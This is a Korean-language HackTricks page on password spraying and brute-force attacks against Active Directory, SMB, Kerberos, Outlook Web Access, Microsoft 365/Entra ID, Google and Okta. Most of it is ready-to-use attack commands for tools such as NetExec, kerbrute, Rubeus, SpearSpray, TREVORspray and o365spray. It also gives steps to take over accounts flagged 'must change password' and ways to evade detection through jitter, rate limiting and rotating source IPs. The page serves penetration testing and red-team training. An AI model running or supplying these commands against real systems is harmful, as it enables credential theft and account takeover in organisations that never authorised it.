# <span class="translation-source-anchor" id="password-spraying--brute-force"></span>비밀번호 스프레이 / 무차별 대입

{{#include ../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="password-spraying"></span>**비밀번호 스프레이**

**유효한 사용자 이름**을 몇 개 찾았다면, 발견한 각 사용자에게 가장 **흔히 사용되는 비밀번호**를 시도해 볼 수 있습니다(환경의 비밀번호 정책을 유념하세요).\
**기본적으로** **최소** **비밀번호** **길이**는 **7**입니다.

흔히 사용되는 사용자 이름 목록도 유용할 수 있습니다: [https://github.com/insidetrust/statistically-likely-usernames](https://github.com/insidetrust/statistically-likely-usernames)

여러 개의 잘못된 비밀번호를 시도하면 **일부 계정이 잠길 수 있음에 유의하세요** (기본값은 10회 초과입니다).

### <span class="translation-source-anchor" id="get-password-policy"></span>비밀번호 정책 확인

사용자 자격 증명이나 도메인 사용자 권한의 셸이 있다면 다음을 사용해 **비밀번호 정책을 확인할 수 있습니다**:

```bash
# From Linux
crackmapexec <IP> -u 'user' -p 'password' --pass-pol

enum4linux -u 'username' -p 'password' -P <IP>

rpcclient -U "" -N 10.10.10.10;
rpcclient $>querydominfo

ldapsearch -h 10.10.10.10 -x -b "DC=DOMAIN_NAME,DC=LOCAL" -s sub "*" | grep -m 1 -B 10 pwdHistoryLength

# From Windows
net accounts

(Get-DomainPolicy)."SystemAccess" #From powerview
```

### <span class="translation-source-anchor" id="exploitation-from-linux-or-all"></span>Linux에서 실행(또는 전체 환경에서 실행)

- **crackmapexec:** 사용:

```bash
crackmapexec smb <IP> -u users.txt -p passwords.txt
# Local Auth Spray (once you found some local admin pass or hash)
## --local-auth flag indicate to only try 1 time per machine
crackmapexec smb --local-auth 10.10.10.10/23 -u administrator -H 10298e182387f9cab376ecd08491764a0 | grep +
```

- SMB/WinRM에서 표적을 지정해 탐지를 최소화하며 스프레이하려면 **NetExec(CME의 후속 도구)** 사용:

```bash
# Optional: generate a hosts entry to ensure Kerberos FQDN resolution
netexec smb <DC_IP> --generate-hosts-file hosts && cat hosts /etc/hosts | sudo sponge /etc/hosts

# Spray a single candidate password against harvested users over SMB
netexec smb <DC_FQDN> -u users.txt -p 'Password123!' \
  --continue-on-success --no-bruteforce --shares

# Validate a hit over WinRM (or use SMB exec methods)
netexec winrm <DC_FQDN> -u <username> -p 'Password123!' -x "whoami"

# Tip: sync your clock before Kerberos-based auth to avoid skew issues
sudo ntpdate <DC_FQDN>
```

- [**kerbrute**](https://github.com/ropnop/kerbrute)(Go) 사용

```bash
# Password Spraying
./kerbrute_linux_amd64 passwordspray -d lab.ropnop.com [--dc 10.10.10.10] domain_users.txt Password123
# Brute-Force
./kerbrute_linux_amd64 bruteuser -d lab.ropnop.com [--dc 10.10.10.10] passwords.lst thoffman
```

- [**spray**](https://github.com/Greenwolf/Spray) _**(계정 잠금을 피하도록 시도 횟수를 지정할 수 있습니다):**_<sup>[[3]](#references)</sup>

```bash
spray.sh -smb <targetIP> <usernameList> <passwordList> <AttemptsPerLockoutPeriod> <LockoutPeriodInMinutes> <DOMAIN>
```

- [**kerbrute**](https://github.com/TarlogicSecurity/kerbrute)(Python) 사용 - 권장하지 않음. 경우에 따라 작동하지 않음<sup>[[2]](#references)</sup>

```bash
python kerbrute.py -domain jurassic.park -users users.txt -passwords passwords.txt -outputfile jurassic_passwords.txt
python kerbrute.py -domain jurassic.park -users users.txt -password Password123 -outputfile jurassic_passwords.txt
```

- **Metasploit**의 `scanner/smb/smb_login` 모듈 사용:

![비밀번호 스프레이 - 무차별 대입: Metasploit의 scanner/smb/smb login 모듈 사용](<../../images/image (745).png>)

- **rpcclient** 사용:<sup>[[6]](#references)</sup>

```bash
# https://www.blackhillsinfosec.com/password-spraying-other-fun-with-rpcclient/
for u in $(cat users.txt); do
    rpcclient -U "$u%Welcome1" -c "getusername;quit" 10.10.10.10 | grep Authority;
done
```

#### <span class="translation-source-anchor" id="from-windows"></span>Windows에서

- 무차별 대입 모듈이 포함된 [Rubeus](https://github.com/Zer1t0/Rubeus) 버전 사용:

```bash
# with a list of users
.\Rubeus.exe brute /users:<users_file> /passwords:<passwords_file> /domain:<domain_name> /outfile:<output_file>

# check passwords for all users in current domain
.\Rubeus.exe brute /passwords:<passwords_file> /outfile:<output_file>
```

- [**Invoke-DomainPasswordSpray**](https://github.com/dafthack/DomainPasswordSpray/blob/master/DomainPasswordSpray.ps1) 사용(기본적으로 도메인에서 사용자를 생성하고, 도메인의 비밀번호 정책을 확인해 그에 따라 시도 횟수를 제한할 수 있습니다):<sup>[[4]](#references)</sup>

```bash
Invoke-DomainPasswordSpray -UserList .\users.txt -Password 123456 -Verbose
```

- [**Invoke-SprayEmptyPassword.ps1**](https://github.com/S3cur3Th1sSh1t/Creds/blob/master/PowershellScripts/Invoke-SprayEmptyPassword.ps1) 사용

```
Invoke-SprayEmptyPassword
```

### <span class="translation-source-anchor" id="identify-and-take-over-password-must-change-at-next-logon-accounts-samr"></span>"다음 로그온 시 비밀번호 변경" 계정 식별 및 탈취(SAMR)

탐지를 최소화하는 방법은 무해한 비밀번호나 빈 비밀번호를 스프레이한 뒤 STATUS_PASSWORD_MUST_CHANGE를 반환하는 계정을 포착하는 것입니다. 이 응답은 비밀번호가 강제로 만료되었으며 이전 비밀번호를 몰라도 변경할 수 있음을 나타냅니다.<sup>[[9]](#references)[[10]](#references)</sup>

Workflow:
- 대상 목록을 만들기 위해 사용자 열거(RID를 통한 SAMR 무차별 대입):

{{#ref}}
../../network-services-pentesting/pentesting-smb/rpcclient-enumeration.md
{{#endref}}

```bash
# NetExec (null/guest) + RID brute to harvest users
netexec smb <dc_fqdn> -u '' -p '' --rid-brute | awk -F'\\\\| ' '/SidTypeUser/ {print $3}' > users.txt
```

- 빈 암호를 뿌리고, 적중할 때마다 계속 진행해 다음 로그인 시 암호를 변경해야 하는 계정을 찾아냅니다:

```bash
# Will show valid, lockout, and STATUS_PASSWORD_MUST_CHANGE among results
netexec smb <DC.FQDN> -u users.txt -p '' --continue-on-success
```

- 적중한 계정마다 NetExec 모듈을 사용해 SAMR을 통해 암호를 변경합니다(‘변경 필요’가 설정된 경우 이전 암호는 필요하지 않음):

```bash
# Strong complexity to satisfy policy
env NEWPASS='P@ssw0rd!2025#' ; \
netexec smb <DC.FQDN> -u <User> -p '' -M change-password -o NEWPASS="$NEWPASS"

# Validate and retrieve domain password policy with the new creds
netexec smb <DC.FQDN> -u <User> -p "$NEWPASS" --pass-pol
```

운영 참고 사항:
- Kerberos 기반 작업을 수행하기 전에 호스트 시계가 DC와 동기화되어 있는지 확인하세요: `sudo ntpdate <dc_fqdn>`.
- 일부 모듈(예: RDP/WinRM)에서 [+]가 (Pwn3d!) 없이 표시되면 자격 증명은 유효하지만 계정에 대화형 로그온 권한이 없다는 뜻입니다.

## <span class="translation-source-anchor" id="brute-force"></span>무차별 대입 공격

```bash
legba kerberos --target 127.0.0.1 --username admin --password wordlists/passwords.txt --kerberos-realm example.org
```

### <span class="translation-source-anchor" id="kerberos-pre-auth-spraying-with-ldap-targeting-and-pso-aware-throttling-spearspray"></span>LDAP 대상 지정 및 PSO 인식형 요청 제한을 사용하는 Kerberos 사전 인증 스프레이(SpearSpray)

Kerberos 사전 인증 기반 스프레이는 SMB/NTLM/LDAP 바인드 시도보다 노이즈를 줄이고 AD 계정 잠금 정책에도 더 잘 부합합니다. SpearSpray는 LDAP 기반 대상 지정, 패턴 엔진, 정책 인식(domain policy + PSO + badPwdCount buffer)을 결합해 정밀하고 안전하게 스프레이합니다. 또한 BloodHound 경로 탐색을 위해 침해된 주체를 Neo4j에 태그할 수 있습니다.<sup>[[1]](#references)</sup>

핵심 아이디어:
- 페이지 처리 및 LDAPS를 지원하는 LDAP 사용자 검색(선택적으로 사용자 지정 LDAP 필터 사용 가능).
- 도메인 잠금 정책 및 PSO 인식 필터링을 통해 구성 가능한 시도 여유분(threshold)을 남겨 사용자가 잠기지 않도록 합니다.
- 빠른 gssapi 바인딩을 사용한 Kerberos 사전 인증 검증(DC에서 4625 대신 4768/4771 이벤트 생성).
- 각 사용자의 pwdLastSet에서 가져온 이름 및 시간 관련 값 등의 변수를 사용하는 패턴 기반 사용자별 암호 생성.
- 스레드, 지터, 초당 최대 요청 수를 통한 처리량 제어.
- BloodHound에서 소유한 사용자로 표시하기 위한 선택적 Neo4j 통합.

기본 사용법 및 검색:

```bash
# List available pattern variables
spearspray -l

# Basic run (LDAP bind over TCP/389)
spearspray -u pentester -p Password123 -d fabrikam.local -dc dc01.fabrikam.local

# LDAPS (TCP/636)
spearspray -u pentester -p Password123 -d fabrikam.local -dc dc01.fabrikam.local --ssl
```

대상 지정 및 패턴 제어:

```bash
# Custom LDAP filter (e.g., target specific OU/attributes)
spearspray -u pentester -p Password123 -d fabrikam.local -dc dc01.fabrikam.local \
  -q "(&(objectCategory=person)(objectClass=user)(department=IT))"

# Use separators/suffixes and an org token consumed by patterns via {separator}/{suffix}/{extra}
spearspray -u pentester -p Password123 -d fabrikam.local -dc dc01.fabrikam.local -sep @-_ -suf !? -x ACME
```

은밀성 및 안전 제어:

```bash
# Control concurrency, add jitter, and cap request rate
spearspray -u pentester -p Password123 -d fabrikam.local -dc dc01.fabrikam.local -t 5 -j 3,5 --max-rps 10

# Leave N attempts in reserve before lockout (default threshold: 2)
spearspray -u pentester -p Password123 -d fabrikam.local -dc dc01.fabrikam.local -thr 2
```

Neo4j/BloodHound 데이터 보강:

```bash
spearspray -u pentester -p Password123 -d fabrikam.local -dc dc01.fabrikam.local -nu neo4j -np bloodhound --uri bolt://localhost:7687
```

패턴 시스템 개요(patterns.txt):

```text
# Example templates consuming per-user attributes and temporal context
{name}{separator}{year}{suffix}
{month_en}{separator}{short_year}{suffix}
{season_en}{separator}{year}{suffix}
{samaccountname}
{extra}{separator}{year}{suffix}
```

사용 가능한 변수:
- {name}, {samaccountname}
- 각 사용자의 pwdLastSet(또는 whenCreated)을 기준으로 한 시간 값: {year}, {short_year}, {month_number}, {month_en}, {season_en}
- 조합 도우미 및 조직 토큰: {separator}, {suffix}, {extra}

운영 참고 사항:
- 가장 권위 있는 badPwdCount 및 정책 관련 정보를 읽으려면 -dc를 사용해 PDC 에뮬레이터에 쿼리하는 것이 좋습니다.
- badPwdCount는 관찰 기간이 지난 뒤 다음 시도에서 초기화됩니다. 안전을 위해 임계값과 타이밍을 고려하세요.
- Kerberos 사전 인증 시도는 DC 원격 분석에서 4768/4771로 나타납니다. 눈에 띄지 않도록 지터와 속도 제한을 적용하세요.

> 팁: SpearSpray의 기본 LDAP 페이지 크기는 200입니다. 필요에 따라 -lps로 조정하세요.

## <span class="translation-source-anchor" id="outlook-web-access"></span>아웃룩 웹 액세스

**Outlook 비밀번호 스프레이**를 위한 도구는 여러 가지 있습니다.

- [MSF Owa_login](https://www.rapid7.com/db/modules/auxiliary/scanner/http/owa_login/) 사용
- [MSF Owa_ews_login](https://www.rapid7.com/db/modules/auxiliary/scanner/http/owa_ews_login/) 사용
- [Ruler](https://github.com/sensepost/ruler) 사용(신뢰할 수 있음!)<sup>[[5]](#references)</sup>
- [DomainPasswordSpray](https://github.com/dafthack/DomainPasswordSpray) 사용(Powershell)
- [MailSniper](https://github.com/dafthack/MailSniper) 사용(Powershell)

이 도구를 사용하려면 사용자 목록과 비밀번호 하나 또는 스프레이에 사용할 소량의 비밀번호 목록이 필요합니다.

```bash
./ruler-linux64 --domain reel2.htb -k brute --users users.txt --passwords passwords.txt --delay 0 --verbose
    [x] Failed: larsson:Summer2020
    [x] Failed: cube0x0:Summer2020
    [x] Failed: a.admin:Summer2020
    [x] Failed: c.cube:Summer2020
    [+] Success: s.svensson:Summer2020
```

## <span class="translation-source-anchor" id="microsoft-365--entra-id"></span>Microsoft 365 및 Entra ID

클라우드 스프레이를 수행하기 전에 먼저 테넌트가 **관리형**, **페더레이션**, **하이브리드** 중 무엇인지 확인하세요. 엔드포인트와 계정 잠금 동작이 온프레미스 AD와 다를 수 있기 때문입니다. Microsoft Entra의 **Smart Lockout**은 반복적인 추측이 잠금 예산에 반영되는 방식을 바꿉니다:<sup>[[7]](#references)</sup>

- **같은 잘못된 비밀번호**를 반복해도 잠금 카운터가 계속 증가하지 않지만, **새로운 후보 비밀번호**를 시도하면 증가합니다.
- **익숙한** 위치와 **낯선** 위치는 카운터를 **별도로** 사용합니다.
- **통과 인증(PTA)** 을 사용하는 테넌트는 잘못된 비밀번호 해시 추적의 이점을 누리지 못하므로, 일반적인 잠금 민감 대상처럼 취급하세요.

실제로는 **라운드당 비밀번호 하나**를 스프레이하고, 라운드 사이에 충분한 간격을 두며, 추측을 보내기 전에 테넌트의 실제 인증 흐름을 파악할 수 있는 도구를 우선적으로 사용하세요.

- [**TREVORspray**](https://github.com/blacklanternsecurity/TREVORspray)를 사용하면 테넌트를 정찰하고 `token_endpoint`를 찾아내며, `msol`/`adfs`/`owa`/`okta`에 스프레이하고 여러 이그레스 IP를 통해 트래픽을 순환시킬 수 있습니다:

```bash
# Enumerate tenant info, autodiscover, and the token endpoint
trevorspray --recon corp.com

# Spray against the discovered token endpoint with delay/jitter
trevorspray -u users.txt -p 'Winter2025!' \
  --url https://login.windows.net/<tenant-id>/oauth2/token \
  --delay 5 --jitter 3 --lockout-delay 60

# Round-robin between multiple SSH egress points
trevorspray -u users.txt -p 'Winter2025!' \
  --url https://login.windows.net/<tenant-id>/oauth2/token \
  --ssh root@1.2.3.4 root@4.3.2.1 --delay 5
```

- [**Spray365**](https://github.com/MarkoH17/Spray365)를 사용하면 재개 가능한 **실행 계획**을 미리 만들고, 인증 순서를 무작위화하며, 잠금 시간대를 벗어나도록 **사용자별 최소 지연 시간**을 적용할 수 있습니다:

```bash
# Generate a plan with shuffled auth order and a per-user minimum delay
python3 spray365.py generate normal -ep plan.s365 -d corp.com \
  -u users.txt -pf passwords.txt --delay 30 -mD 1800 \
  -S -rUA

# Execute the plan and abort after observing several lockouts
python3 spray365.py spray -ep plan.s365 -l 5
```

- [**o365spray**](https://github.com/0xZDH/o365spray)를 사용하면 테넌트를 검증하고, `onedrive`와 같은 모듈로 사용자를 열거하며, 잠금 기간마다 사용자당 **한 번만 시도**하면서 `oauth2` 또는 `adfs`를 통해 스프레이할 수 있습니다. 이미 FireProx API가 있다면 `--proxy-url`로 전달해 원본 IP를 분산하세요:

```bash
o365spray --validate --domain corp.com
o365spray --enum -U users.txt --domain corp.com --enum-module onedrive
o365spray --spray -U valid.txt -P passwords.txt --count 1 --lockout 15 --domain corp.com
```

최근 공격자들의 수법은 **분산 클라우드 스프레이** 방식으로도 발전했습니다. [**TeamFiltration**](https://github.com/Flangvik/TeamFiltration)은 시간 범위 설정, 비밀번호 섞기, ADFS/M365 스프레이, 인증 후 자동 유출을 지원합니다. 최근 실제 악용 사례에서는 **Microsoft Teams API**를 이용한 계정 열거와 **AWS 리전 순환**을 통해 여러 지역의 원본 IP에서 스프레이 공격을 분산하기도 했습니다.<sup>[[8]](#references)</sup>

## Google

- [https://github.com/ustayready/CredKing/blob/master/credking.py](https://github.com/ustayready/CredKing/blob/master/credking.py)

## Okta

- [https://github.com/ustayready/CredKing/blob/master/credking.py](https://github.com/ustayready/CredKing/blob/master/credking.py)
- [https://github.com/Rhynorater/Okta-Password-Sprayer](https://github.com/Rhynorater/Okta-Password-Sprayer)
- [https://github.com/knavesec/CredMaster](https://github.com/knavesec/CredMaster)

## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [SpearSpray – 사용자 인텔리전스로 Active Directory 비밀번호 스프레이 강화](https://github.com/sikumy/spearspray)
- [2] [TarlogicSecurity/kerbrute – Impacket을 이용한 Kerberos 무차별 대입(Python)](https://github.com/TarlogicSecurity/kerbrute)
- [3] [Spray – Active Directory 자격 증명용 비밀번호 스프레이 도구](https://github.com/Greenwolf/Spray)
- [4] [Active Directory 비밀번호 스프레이](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/active-directory-password-spraying)
- [5] [Outlook Web Access 비밀번호 스프레이: 원격 셸](https://www.ired.team/offensive-security/initial-access/password-spraying-outlook-web-access-remote-shell)
- [6] [RPCCLIENT를 이용한 비밀번호 스프레이와 기타 재미있는 작업](https://www.blackhillsinfosec.com/?p=5296)
- [7] [Microsoft Entra 스마트 잠금](https://learn.microsoft.com/en-us/entra/identity/authentication/howto-password-smart-lockout)
- [8] [Proofpoint: 공격자들이 TeamFiltration을 동원해 계정 탈취 캠페인 진행](https://www.proofpoint.com/us/blog/threat-insight/attackers-unleash-teamfiltration-account-takeover-campaign)
- [9] [HTB Sendai – 0xdf: 스프레이에서 gMSA를 거쳐 DA/SYSTEM까지](https://0xdf.gitlab.io/2025/08/28/htb-sendai.html)
- [10] [HTB: Baby — 익명 LDAP → 비밀번호 스프레이 → SeBackupPrivilege → 도메인 관리자](https://0xdf.gitlab.io/2025/09/19/htb-baby.html)

{{#include ../../banners/hacktricks-training.md}}
